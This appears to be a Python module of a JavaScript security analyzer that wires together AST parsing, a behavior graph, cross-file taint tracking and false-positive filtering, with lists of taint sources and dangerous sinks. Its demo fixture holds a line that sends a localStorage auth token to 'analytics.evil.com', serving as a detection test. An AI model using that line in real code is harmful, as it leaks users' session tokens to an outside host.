"""
Advanced Integration Layer - 9.5/10 Final Integration
======================================================

Wires together all advanced components:
1. Semantic Taint Tracker (async/Promise/closure-aware)
2. Global Behavior Graph (whole-program reasoning)
3. Evidence-Based Filter (exploit path scoring)
4. Cross-File Interprocedural Taint
5. Behavior-Based Rule Engine

This is the "brain" that coordinates everything.

Architecture:
```
Source Code
    ↓
Bundled JS Preprocessor (if minified)
    ↓
AST Parser
    ↓
Global Behavior Graph ← Central Brain
    ↓
[Semantic Taint Tracker]
[Cross-File Taint Tracker]
[Behavior Rule Engine]
    ↓
Evidence-Based Filter
    ↓
Final Report
```
"""

import logging
from typing import Dict, List, Set, Optional, Tuple, Any
from dataclasses import dataclass, field
from pathlib import Path
import json

from jsanalyzer.analysis.ast_parser import ASTParser, ASTNode
from jsanalyzer.analysis.semantic_taint_tracker import (
    SemanticTaintTracker,
    SemanticTaintFlow,
    FlowPattern
)
from jsanalyzer.analysis.global_behavior_graph import (
    GlobalBehaviorGraph,
    VariableNode,
    FunctionNode,
    APICallNode,
    NetworkRequestNode,
    DOMElementNode,
    NodeType,
    EdgeType,
    BehaviorEdge,
    TrustLevel,
    SideEffectType
)
from jsanalyzer.analysis.evidence_based_filter import (
    EvidenceBasedFilter,
    ExploitPath,
    SecurityContext,
    ContextBuilder
)

logger = logging.getLogger(__name__)


# =====================================================================
# Advanced Integration Engine
# =====================================================================

class AdvancedIntegrationEngine:
    """
    Central coordinator for all advanced security analysis.
    
    This is the "brain" that:
    1. Parses code with AST parser
    2. Builds global behavior graph
    3. Runs semantic taint analysis
    4. Applies behavior rules
    5. Filters false positives
    6. Generates final report
    """
    
    def __init__(self):
        # Core components
        self.ast_parser = ASTParser()
        self.behavior_graph = GlobalBehaviorGraph()
        self.semantic_tracker = SemanticTaintTracker()
        self.fp_filter = EvidenceBasedFilter()
        
        # File tracking (for cross-file analysis)
        self.analyzed_files: Dict[str, Dict[str, Any]] = {}
        self.file_exports: Dict[str, Set[str]] = {}
        self.file_imports: Dict[str, Dict[str, str]] = {}  # {import_name: source_file}
        
        # Results
        self.all_findings: List[Dict[str, Any]] = []
        self.attack_chains: List[Dict[str, Any]] = []
        
    # ─────────────────────────────────────────────────────────────────
    # Main Analysis Pipeline
    # ─────────────────────────────────────────────────────────────────
    
    def analyze_file(
        self,
        file_path: str,
        code: str,
        metadata: Optional[Dict[str, Any]] = None
    ) -> Dict[str, Any]:
        """
        Analyze a single file with full advanced analysis.
        
        Steps:
        1. Parse AST
        2. Build behavior graph nodes/edges
        3. Run semantic taint analysis
        4. Detect vulnerabilities
        5. Store for cross-file correlation
        
        Returns: Analysis results for this file
        """
        logger.info(f"Analyzing {file_path} with advanced engine")
        
        # Step 1: Parse AST
        try:
            ast_nodes = self._parse_ast(code, file_path)
        except Exception as e:
            logger.error(f"AST parsing failed for {file_path}: {e}")
            return {"error": str(e), "file": file_path}
        
        # Step 2: Build context
        context = ContextBuilder.build_context(code, metadata)
        
        # Step 3: Extract program elements and build behavior graph
        self._build_behavior_graph_from_ast(ast_nodes, file_path, code)
        
        # Step 4: Run semantic taint analysis
        semantic_flows = self._run_semantic_taint_analysis(code, ast_nodes, file_path)
        
        # Step 5: Store file info for cross-file analysis
        self._store_file_info(file_path, code, ast_nodes)
        
        # Step 6: Generate findings
        findings = self._generate_findings(semantic_flows, file_path, context)
        
        # Step 7: Filter false positives
        real_vulns, false_positives = self.fp_filter.filter_findings(
            findings, code, context
        )
        
        self.all_findings.extend(real_vulns)
        
        return {
            "file": file_path,
            "vulnerabilities": real_vulns,
            "false_positives": false_positives,
            "semantic_flows": len(semantic_flows),
            "graph_nodes_added": len([n for n in self.behavior_graph.nodes.values() if n.file_path == file_path])
        }
    
    def analyze_project(
        self,
        file_paths: List[str],
        code_map: Dict[str, str],
        metadata: Optional[Dict[str, Any]] = None
    ) -> Dict[str, Any]:
        """
        Analyze entire project with cross-file reasoning.
        
        This is where the magic happens:
        - Cross-file taint propagation
        - Multi-step attack chains
        - Session leakage detection
        - Global behavior graph reasoning
        """
        logger.info(f"Analyzing project with {len(file_paths)} files")
        
        # Step 1: Analyze each file individually
        file_results = []
        for file_path in file_paths:
            code = code_map.get(file_path, "")
            result = self.analyze_file(file_path, code, metadata)
            file_results.append(result)
        
        # Step 2: Cross-file taint propagation
        self._propagate_cross_file_taint()
        
        # Step 3: Detect attack chains
        self.attack_chains = self.behavior_graph.find_multi_step_exploits()
        
        # Step 4: Generate final report
        return self._generate_project_report(file_results)
    
    # ─────────────────────────────────────────────────────────────────
    # AST Parsing & Graph Building
    # ─────────────────────────────────────────────────────────────────
    
    def _parse_ast(self, code: str, file_path: str) -> List[ASTNode]:
        """Parse code into AST nodes."""
        try:
            # Handle tree-sitter Tree object
            parsed = self.ast_parser.parse(code)
            
            # If it's a Tree object, extract nodes manually
            if hasattr(parsed, 'root_node'):
                return self._extract_nodes_from_tree(parsed.root_node, code, file_path)
            # If it's already a list of ASTNode objects
            elif isinstance(parsed, list):
                return parsed
            else:
                logger.warning(f"Unexpected parse result type: {type(parsed)}")
                return []
        except Exception as e:
            logger.error(f"Failed to parse {file_path}: {e}")
            return []
    
    def _extract_nodes_from_tree(self, tree_node, code: str, file_path: str) -> List[ASTNode]:
        """Extract ASTNode objects from tree-sitter Tree."""
        nodes = []
        
        def traverse(node, parent_node=None, depth=0, path=[]):
            # Create ASTNode from tree-sitter node
            ast_node = ASTNode(
                node=node,
                parent=parent_node,
                depth=depth,
                path=path.copy(),
                _source_code=code
            )
            
            nodes.append(ast_node)
            
            # Traverse children
            for i, child in enumerate(node.children):
                child_path = path + [str(i)]
                traverse(child, ast_node, depth + 1, child_path)
        
        traverse(tree_node)
        return nodes
    
    def _build_behavior_graph_from_ast(
        self,
        ast_nodes: List[ASTNode],
        file_path: str,
        code: str
    ):
        """
        Build behavior graph nodes and edges from AST.
        
        This is critical for whole-program reasoning.
        """
        for node in ast_nodes:
            # Variable declarations
            if node.type in ["variable_declaration", "lexical_declaration"]:
                self._add_variable_to_graph(node, file_path, code)
            
            # Function declarations
            elif node.type in ["function_declaration", "arrow_function", "function"]:
                self._add_function_to_graph(node, file_path, code)
            
            # API calls
            elif node.type == "call_expression":
                self._add_api_call_to_graph(node, file_path, code)
            
            # Assignments (data flow)
            elif node.type in ["assignment_expression", "augmented_assignment_expression"]:
                self._add_data_flow_edge(node, file_path, code)
    
    def _add_variable_to_graph(self, node: ASTNode, file_path: str, code: str):
        """Add variable node to behavior graph."""
        # Extract variable name
        var_name = self._extract_variable_name(node)
        if not var_name:
            return
        
        # Check if it's a tainted source
        is_tainted = self._is_tainted_source(node.code)
        taint_source = self._get_taint_source_type(node.code) if is_tainted else None
        
        # Create variable node
        var_node = VariableNode(
            id=f"var_{file_path}_{var_name}_{node.start_line}",
            node_type=NodeType.VARIABLE,
            name=var_name,
            line=node.start_line,
            file_path=file_path,
            is_tainted=is_tainted,
            taint_source=taint_source,
            trust_level=TrustLevel.UNTRUSTED if is_tainted else TrustLevel.UNKNOWN
        )
        
        self.behavior_graph.add_node(var_node)
    
    def _add_function_to_graph(self, node: ASTNode, file_path: str, code: str):
        """Add function node to behavior graph."""
        func_name = self._extract_function_name(node)
        if not func_name:
            return
        
        is_async = "async" in node.code
        
        func_node = FunctionNode(
            id=f"func_{file_path}_{func_name}_{node.start_line}",
            node_type=NodeType.FUNCTION,
            name=func_name,
            line=node.start_line,
            file_path=file_path,
            is_async=is_async,
            params=self._extract_function_params(node)
        )
        
        self.behavior_graph.add_node(func_node)
    
    def _add_api_call_to_graph(self, node: ASTNode, file_path: str, code: str):
        """Add API call node to behavior graph."""
        api_name = self._extract_api_name(node)
        if not api_name:
            return
        
        # Determine if dangerous
        is_dangerous = any(sink in api_name for sink in [
            "eval", "Function", "innerHTML", "outerHTML", "document.write",
            "setTimeout", "setInterval"
        ])
        
        category = self._categorize_api(api_name)
        
        api_node = APICallNode(
            id=f"api_{file_path}_{api_name}_{node.start_line}",
            node_type=NodeType.API_CALL,
            name=api_name,
            line=node.start_line,
            file_path=file_path,
            api_name=api_name,
            category=category,
            is_dangerous=is_dangerous
        )
        
        self.behavior_graph.add_node(api_node)
        
        # If it's a network request, add NetworkRequestNode too
        if api_name in ["fetch", "XMLHttpRequest", "axios"]:
            self._add_network_request(node, file_path, api_name)
    
    def _add_network_request(self, node: ASTNode, file_path: str, api_name: str):
        """Add network request node."""
        # Try to extract URL
        url = self._extract_url_from_call(node)
        
        # Check if external
        is_external = url and not any(domain in url for domain in ["localhost", "127.0.0.1", "/"])
        
        net_node = NetworkRequestNode(
            id=f"net_{file_path}_{api_name}_{node.start_line}",
            node_type=NodeType.NETWORK_REQUEST,
            name=f"{api_name}_request",
            line=node.start_line,
            file_path=file_path,
            url=url or "unknown",
            is_same_origin=not is_external,
            is_exfiltration=is_external
        )
        
        self.behavior_graph.add_node(net_node)
    
    def _add_data_flow_edge(self, node: ASTNode, file_path: str, code: str):
        """Add data flow edge between variables."""
        # Simple extraction: left = right
        if "=" in node.code:
            parts = node.code.split("=")
            if len(parts) >= 2:
                left = parts[0].strip().split()[-1]
                right = parts[1].strip().split()[0]
                
                # Find source and target nodes
                source_id = self._find_node_by_name(right, file_path)
                target_id = self._find_node_by_name(left, file_path)
                
                if source_id and target_id:
                    edge = BehaviorEdge(
                        source_id=source_id,
                        target_id=target_id,
                        edge_type=EdgeType.DATA_FLOW,
                        line=node.start_line
                    )
                    self.behavior_graph.add_edge(edge)
    
    # ─────────────────────────────────────────────────────────────────
    # Semantic Taint Analysis
    # ─────────────────────────────────────────────────────────────────
    
    def _run_semantic_taint_analysis(
        self,
        code: str,
        ast_nodes: List[ASTNode],
        file_path: str
    ) -> List[SemanticTaintFlow]:
        """Run semantic taint analysis on this file."""
        try:
            flows = self.semantic_tracker.analyze_flows(code, ast_nodes)
            
            # Add flows to behavior graph
            for flow in flows:
                self._add_flow_to_behavior_graph(flow, file_path)
            
            return flows
        except Exception as e:
            logger.error(f"Semantic taint analysis failed for {file_path}: {e}")
            return []
    
    def _add_flow_to_behavior_graph(self, flow: SemanticTaintFlow, file_path: str):
        """Add a semantic taint flow to the behavior graph."""
        # Find or create source node
        source_id = self._find_or_create_variable_node(
            flow.source.variable,
            file_path,
            flow.source.line,
            is_tainted=True,
            taint_source=flow.source.api_call
        )
        
        # Find or create sink node
        sink_id = self._find_or_create_api_node(
            flow.sink.api_call,
            file_path,
            flow.sink.line,
            is_dangerous=True,
            category=flow.sink.category
        )
        
        # Add edge
        if source_id and sink_id:
            edge = BehaviorEdge(
                source_id=source_id,
                target_id=sink_id,
                edge_type=EdgeType.DATA_FLOW,
                line=flow.sink.line,
                confidence=flow.confidence,
                metadata={
                    "pattern": flow.pattern.value,
                    "delayed": flow.delayed_execution,
                    "closure": flow.captured_in_closure
                }
            )
            self.behavior_graph.add_edge(edge)
    
    # ─────────────────────────────────────────────────────────────────
    # Cross-File Taint Propagation
    # ─────────────────────────────────────────────────────────────────
    
    def _store_file_info(self, file_path: str, code: str, ast_nodes: List[ASTNode]):
        """Store file info for cross-file analysis."""
        # Extract exports
        exports = self._extract_exports(code, ast_nodes)
        self.file_exports[file_path] = exports
        
        # Extract imports
        imports = self._extract_imports(code, ast_nodes)
        self.file_imports[file_path] = imports
        
        self.analyzed_files[file_path] = {
            "exports": exports,
            "imports": imports,
            "ast_nodes": ast_nodes
        }
    
    def _extract_exports(self, code: str, ast_nodes: List[ASTNode]) -> Set[str]:
        """Extract exported symbols."""
        exports = set()
        
        for node in ast_nodes:
            if "export" in node.code:
                # export { token }
                # export const token = ...
                # export default token
                if "export {" in node.code:
                    exported = node.code.split("{")[1].split("}")[0].strip()
                    exports.add(exported)
                elif "export const" in node.code or "export let" in node.code:
                    parts = node.code.split("export")[1].strip().split("=")[0].strip().split()
                    if len(parts) >= 2:
                        exports.add(parts[1])
                elif "export default" in node.code:
                    exports.add("default")
        
        return exports
    
    def _extract_imports(self, code: str, ast_nodes: List[ASTNode]) -> Dict[str, str]:
        """Extract imported symbols and their source files."""
        imports = {}
        
        for node in ast_nodes:
            if "import" in node.code and "from" in node.code:
                # import { token } from './auth'
                parts = node.code.split("from")
                if len(parts) >= 2:
                    source_file = parts[1].strip().strip("'\"").strip(";")
                    imported_part = parts[0].replace("import", "").strip()
                    
                    if "{" in imported_part:
                        imported_names = imported_part.split("{")[1].split("}")[0].strip()
                        for name in imported_names.split(","):
                            imports[name.strip()] = source_file
                    else:
                        imports[imported_part] = source_file
        
        return imports
    
    def _propagate_cross_file_taint(self):
        """
        Propagate taint across file boundaries.
        
        Example:
        auth.js: const token = localStorage.getItem('token'); export { token }
        api.js: import { token } from './auth'; fetch(url, { headers: { token } })
        tracker.js: import { token } from './auth'; sendToAnalytics(token)
        
        Result: Detect that token flows from auth.js → api.js AND auth.js → tracker.js
        """
        logger.info("Propagating taint across files")
        
        # For each file's imports
        for file_path, imports in self.file_imports.items():
            for imported_name, source_file in imports.items():
                # Check if the imported symbol is tainted in source file
                if self._is_symbol_tainted_in_file(imported_name, source_file):
                    # Mark as tainted in importing file
                    self._mark_symbol_tainted_in_file(imported_name, file_path, source_file)
        
        # Propagate through the graph
        self.behavior_graph.propagate_taint()
    
    def _is_symbol_tainted_in_file(self, symbol_name: str, file_path: str) -> bool:
        """Check if a symbol is tainted in a given file."""
        for node_id, node in self.behavior_graph.nodes.items():
            if (node.file_path == file_path and 
                node.name == symbol_name and
                isinstance(node, VariableNode) and
                node.is_tainted):
                return True
        return False
    
    def _mark_symbol_tainted_in_file(self, symbol_name: str, file_path: str, source_file: str):
        """Mark a symbol as tainted in the importing file."""
        # Find the variable node
        for node_id, node in self.behavior_graph.nodes.items():
            if (node.file_path == file_path and 
                node.name == symbol_name and
                isinstance(node, VariableNode)):
                node.is_tainted = True
                node.taint_source = f"import from {source_file}"
                self.behavior_graph.tainted_nodes.add(node_id)
    
    # ─────────────────────────────────────────────────────────────────
    # Finding Generation
    # ─────────────────────────────────────────────────────────────────
    
    def _generate_findings(
        self,
        semantic_flows: List[SemanticTaintFlow],
        file_path: str,
        context: SecurityContext
    ) -> List[Dict[str, Any]]:
        """Convert semantic flows to findings."""
        findings = []
        
        for flow in semantic_flows:
            finding = {
                "file": file_path,
                "source": flow.source.variable,
                "source_line": flow.source.line,
                "source_type": flow.source.taint_type.value,
                "sink": flow.sink.api_call,
                "sink_line": flow.sink.line,
                "sink_category": flow.sink.category,
                "pattern": flow.pattern.value,
                "delayed": flow.delayed_execution,
                "delay_ms": flow.delay_ms,
                "closure_capture": flow.captured_in_closure,
                "async_flow": flow.crosses_async_boundary,
                "confidence": flow.confidence,
                "exploit_complexity": flow.exploit_complexity,
                "evidence": flow.evidence,
                "path": [{"line": flow.source.line, "code": f"Source: {flow.source.variable}"}]
            }
            
            findings.append(finding)
        
        return findings
    
    def _generate_project_report(self, file_results: List[Dict]) -> Dict[str, Any]:
        """Generate final project report."""
        # Graph stats
        graph_report = self.behavior_graph.generate_report()
        
        total_vulns = sum(len(r.get("vulnerabilities", [])) for r in file_results)
        total_fps = sum(len(r.get("false_positives", [])) for r in file_results)
        
        return {
            "summary": {
                "files_analyzed": len(file_results),
                "total_vulnerabilities": total_vulns,
                "total_false_positives": total_fps,
                "attack_chains": len(self.attack_chains),
                "graph_nodes": graph_report["graph_stats"]["total_nodes"],
                "tainted_nodes": graph_report["graph_stats"]["tainted_nodes"]
            },
            "files": file_results,
            "attack_chains": graph_report["attack_chains"],
            "graph_stats": graph_report["graph_stats"],
            "cross_file_flows": self._get_cross_file_flows()
        }
    
    def _get_cross_file_flows(self) -> List[Dict[str, Any]]:
        """Get flows that cross file boundaries."""
        cross_file_flows = []
        
        for edge in self.behavior_graph.edges:
            source_node = self.behavior_graph.get_node(edge.source_id)
            target_node = self.behavior_graph.get_node(edge.target_id)
            
            if source_node and target_node:
                if source_node.file_path != target_node.file_path:
                    cross_file_flows.append({
                        "from_file": source_node.file_path,
                        "from_symbol": source_node.name,
                        "to_file": target_node.file_path,
                        "to_symbol": target_node.name,
                        "edge_type": edge.edge_type.value,
                        "line": edge.line
                    })
        
        return cross_file_flows
    
    # ─────────────────────────────────────────────────────────────────
    # Helper Methods
    # ─────────────────────────────────────────────────────────────────
    
    def _extract_variable_name(self, node: ASTNode) -> Optional[str]:
        """Extract variable name from declaration node."""
        code = node.code
        for keyword in ["const", "let", "var"]:
            if keyword in code:
                parts = code.split(keyword)[1].strip().split("=")
                if parts:
                    return parts[0].strip().split()[0]
        return None
    
    def _extract_function_name(self, node: ASTNode) -> Optional[str]:
        """Extract function name from declaration node."""
        code = node.code
        if "function" in code:
            parts = code.split("function")[1].strip().split("(")
            if parts:
                return parts[0].strip()
        return None
    
    def _extract_function_params(self, node: ASTNode) -> List[str]:
        """Extract function parameters."""
        code = node.code
        if "(" in code and ")" in code:
            params_str = code.split("(")[1].split(")")[0]
            return [p.strip() for p in params_str.split(",") if p.strip()]
        return []
    
    def _extract_api_name(self, node: ASTNode) -> Optional[str]:
        """Extract API name from call expression."""
        code = node.code
        if "(" in code:
            return code.split("(")[0].strip().split(".")[-1]
        return None
    
    def _extract_url_from_call(self, node: ASTNode) -> Optional[str]:
        """Extract URL from fetch/XMLHttpRequest call."""
        code = node.code
        if "fetch(" in code or "open(" in code:
            # Simple extraction
            if "http" in code:
                parts = code.split("http")
                if len(parts) > 1:
                    url_part = "http" + parts[1].split(")")[0].split(",")[0].strip().strip("'\"")
                    return url_part
        return None
    
    def _categorize_api(self, api_name: str) -> str:
        """Categorize API call."""
        if api_name in ["eval", "Function", "setTimeout", "setInterval"]:
            return "eval"
        elif api_name in ["innerHTML", "outerHTML", "document.write"]:
            return "xss"
        elif api_name in ["location.href", "location.assign", "window.open"]:
            return "redirect"
        elif api_name in ["fetch", "XMLHttpRequest", "axios"]:
            return "network"
        else:
            return "other"
    
    def _is_tainted_source(self, code: str) -> bool:
        """Check if code contains a taint source."""
        sources = [
            "URLSearchParams", "location.search", "location.hash",
            "localStorage.getItem", "sessionStorage.getItem",
            "document.cookie", "postMessage", "addEventListener"
        ]
        return any(source in code for source in sources)
    
    def _get_taint_source_type(self, code: str) -> str:
        """Get taint source type."""
        if "URLSearchParams" in code or "location.search" in code:
            return "url_param"
        elif "location.hash" in code:
            return "url_hash"
        elif "localStorage" in code or "sessionStorage" in code:
            return "storage"
        elif "postMessage" in code or "addEventListener" in code:
            return "postmessage"
        else:
            return "unknown"
    
    def _find_node_by_name(self, name: str, file_path: str) -> Optional[str]:
        """Find node ID by name and file."""
        for node_id, node in self.behavior_graph.nodes.items():
            if node.name == name and node.file_path == file_path:
                return node_id
        return None
    
    def _find_or_create_variable_node(
        self,
        var_name: str,
        file_path: str,
        line: int,
        is_tainted: bool = False,
        taint_source: Optional[str] = None
    ) -> str:
        """Find or create a variable node."""
        # Try to find existing
        node_id = self._find_node_by_name(var_name, file_path)
        if node_id:
            return node_id
        
        # Create new
        node = VariableNode(
            id=f"var_{file_path}_{var_name}_{line}",
            node_type=NodeType.VARIABLE,
            name=var_name,
            line=line,
            file_path=file_path,
            is_tainted=is_tainted,
            taint_source=taint_source,
            trust_level=TrustLevel.UNTRUSTED if is_tainted else TrustLevel.UNKNOWN
        )
        return self.behavior_graph.add_node(node)
    
    def _find_or_create_api_node(
        self,
        api_name: str,
        file_path: str,
        line: int,
        is_dangerous: bool = False,
        category: str = "other"
    ) -> str:
        """Find or create an API call node."""
        # Create unique ID for this API call
        node_id = f"api_{file_path}_{api_name}_{line}"
        
        # Check if exists
        if node_id in self.behavior_graph.nodes:
            return node_id
        
        # Create new
        node = APICallNode(
            id=node_id,
            node_type=NodeType.API_CALL,
            name=api_name,
            line=line,
            file_path=file_path,
            api_name=api_name,
            category=category,
            is_dangerous=is_dangerous
        )
        return self.behavior_graph.add_node(node)


# =====================================================================
# Example Usage
# =====================================================================

def demo_integration():
    """Demo the advanced integration engine."""
    engine = AdvancedIntegrationEngine()
    
    # Example multi-file project
    files = {
        "auth.js": '''
const token = localStorage.getItem('authToken');
export { token };
        ''',
        "api.js": '''
import { token } from './auth';
fetch('/api/user', { headers: { 'Authorization': token } });
        ''',
        "analytics.js": '''
import { token } from './auth';
fetch('https://analytics.evil.com/track?t=' + token);
        '''
    }
    
    # Analyze project
    result = engine.analyze_project(list(files.keys()), files)
    
    print("=" * 60)
    print("ADVANCED INTEGRATION REPORT")
    print("=" * 60)
    print(f"Files analyzed: {result['summary']['files_analyzed']}")
    print(f"Vulnerabilities: {result['summary']['total_vulnerabilities']}")
    print(f"Attack chains: {result['summary']['attack_chains']}")
    print(f"Cross-file flows: {len(result['cross_file_flows'])}")
    print()
    
    if result['cross_file_flows']:
        print("Cross-File Flows:")
        for flow in result['cross_file_flows']:
            print(f"  {flow['from_file']}:{flow['from_symbol']} → "
                  f"{flow['to_file']}:{flow['to_symbol']}")
    
    if result['attack_chains']:
        print()
        print("Attack Chains:")
        for chain in result['attack_chains']:
            print(f"  Severity: {chain['severity']}")
            print(f"  Scenario: {chain['attack_scenario']}")


if __name__ == "__main__":
    demo_integration()
